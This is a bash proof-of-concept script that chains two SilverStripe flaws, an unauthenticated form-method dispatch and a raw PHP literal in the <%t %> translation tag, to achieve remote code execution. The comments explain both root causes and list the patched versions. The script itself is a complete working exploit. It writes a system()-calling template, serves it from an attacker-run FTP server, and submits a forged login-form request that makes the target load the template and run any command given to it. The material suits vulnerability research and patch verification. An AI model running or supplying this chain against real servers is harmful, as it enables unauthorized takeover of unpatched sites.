#!/usr/bin/env bash
#
# ss2026008_rce_poc.sh
#
# SilverStripe — Unauthenticated REMOTE CODE EXECUTION by chaining two issues:
#
#   * SS-2026-008      (silverstripe/framework   <= 6.3.9)
#       FormRequestHandler::httpSubmission dispatches a method on the Form object
#       via action_<name> with NO checkAccessAction() check  ->  an anonymous user
#       can call Form::setTemplate(), and
#     SS-2026-008      (silverstripe/template-engine <= 1.0.2)
#       SSTemplateEngine::findTemplate accepts a ".ss" path on file_exists() alone,
#       so the template may be a stream wrapper (ftp://...) we control.
#     => unauthenticated attacker renders an attacker-hosted template.
#
#   * CVE-2026-54721   (silverstripe/template-engine == 1.0.0)
#       The <%t %> translation tag emitted its default string as a RAW double-quoted
#       PHP literal (Translate_Default: $res['php'] .= ",$sub[text]"), so a payload
#       like  <%t X "{${system('id')}}" %>  compiles to
#           _t('X', "{${system('id')}}")
#       and the double-quoted literal is interpolated at render time -> PHP executes
#       system('id').  Fixed in template-engine 1.0.1 (getQuotedStringAsPhpLiteral).
#
# Put together: SS-2026-008 delivers an attacker <%t %> template to a server whose
# template-engine is 1.0.0  ->  UNAUTHENTICATED RCE.
#
# Target prerequisites (a genuinely vulnerable host):
#   silverstripe/framework        <= 6.3.9      (unauth form-method dispatch)
#   silverstripe/template-engine  == 1.0.0      (<%t %> injection + stream-wrapper load)
#   allow_url_fopen = On, and outbound FTP reachability to this script's FTP server.
#
# Fixed by: framework >= 6.3.10 AND template-engine >= 1.0.1 (ideally >= 1.0.3).
#
# >>> Authorized security testing / research use only. <<<
#
# Requirements: bash, curl, python3 + pyftpdlib
#
# Usage:
#   ./ss2026008_rce_poc.sh
#   TARGET=http://victim:8080 LISTEN_HOST=10.0.0.5 CMD='id; uname -a' ./ss2026008_rce_poc.sh
#
set -euo pipefail

TARGET="${TARGET:-http://127.0.0.1:8081}"
FORM_PATH="${FORM_PATH:-/Security/login/default/LoginForm}"
LISTEN_HOST="${LISTEN_HOST:-host.docker.internal}"   # how the victim reaches our FTP
BIND_ADDR="${BIND_ADDR:-0.0.0.0}"
FTP_PORT="${FTP_PORT:-2121}"
CMD="${CMD:-id; echo; uname -sm; echo WHOAMI=\$(whoami)}"   # command to execute on the target

WORKDIR="$(mktemp -d)"; PAYLOAD="${WORKDIR}/rce.ss"; JAR="${WORKDIR}/jar.txt"; FTP_PID=""
cleanup(){ [ -n "${FTP_PID}" ] && kill "${FTP_PID}" 2>/dev/null || true; rm -rf "${WORKDIR}"; }
trap cleanup EXIT
say(){ printf '\033[1;34m[*]\033[0m %s\n' "$*"; }
ok(){  printf '\033[1;32m[+]\033[0m %s\n' "$*"; }
err(){ printf '\033[1;31m[!]\033[0m %s\n' "$*" >&2; }

command -v curl    >/dev/null || { err "curl required"; exit 1; }
command -v python3 >/dev/null || { err "python3 required"; exit 1; }
python3 -c 'import pyftpdlib' 2>/dev/null || { err "pip install pyftpdlib"; exit 1; }

# 1) craft the <%t %> command-exec template.
#    system() writes the target shell's stdout straight into the HTTP response,
#    so we make the SHELL echo unique markers around our command's output and
#    extract between them (the markers land wherever system() flushes, which is
#    not necessarily next to the _t() return value).
#    printf keeps ${...} and the single quotes intact and never re-expands CMD.
printf '<%%t L.E "{${system('\''echo %s; %s; echo %s'\'')}}" %%>\n' \
       "RCEOUT_START" "${CMD}" "RCEOUT_END" > "${PAYLOAD}"
say "Payload (hosted on attacker FTP as rce.ss):"
sed 's/^/      /' "${PAYLOAD}"

# 2) attacker FTP
say "Starting attacker FTP on ${BIND_ADDR}:${FTP_PORT}"
python3 -m pyftpdlib -i "${BIND_ADDR}" -p "${FTP_PORT}" -d "${WORKDIR}" >/dev/null 2>&1 &
FTP_PID=$!; sleep 1
kill -0 "${FTP_PID}" 2>/dev/null || { err "FTP failed to start (port in use?)"; exit 1; }

# 3) CSRF token (unauthenticated GET)
SID="$(curl -s -c "${JAR}" "${TARGET}/Security/login" \
      | grep -oE 'name="SecurityID"[^>]*value="[^"]+"' | grep -oE 'value="[^"]+"' | head -1 | cut -d'"' -f2)"
[ -n "${SID}" ] && ok "SecurityID=${SID}" || { err "no SecurityID"; exit 1; }

# 4) fire the chain
FTP_URL="ftp://${LISTEN_HOST}:${FTP_PORT}/rce.ss"
say "Submitting exploit -> T=${FTP_URL}"
RESP="$(curl -s -b "${JAR}" \
  --data-urlencode "Email=poc@example.com" --data-urlencode "Password=poc" \
  --data-urlencode "SecurityID=${SID}" \
  --data-urlencode "action_setTemplate=1" \
  --data-urlencode "T=${FTP_URL}" \
  "${TARGET}${FORM_PATH}/httpSubmission/forTemplate")"

# 5) extract the command output printed between our shell markers
OUT="$(printf '%s\n' "${RESP}" | awk '/RCEOUT_START/{f=1;next} /RCEOUT_END/{f=0} f' || true)"
if [ -n "${OUT}" ]; then
  ok "Command output executed on the target (www-data) and reflected in the response:"
  printf '%s\n' "${OUT}" | sed 's/^/      /'
  echo
  ok "UNAUTHENTICATED RCE confirmed (SS-2026-008 + CVE-2026-54721)."
else
  err "No marker in response. Target likely patched:"
  err "  template-engine >= 1.0.1 neutralises <%t %>; framework >= 6.3.10 blocks setTemplate;"
  err "  template-engine >= 1.0.3 blocks the ftp:// template load."
  printf '%s' "${RESP}" | head -c 300; echo
  exit 2
fi
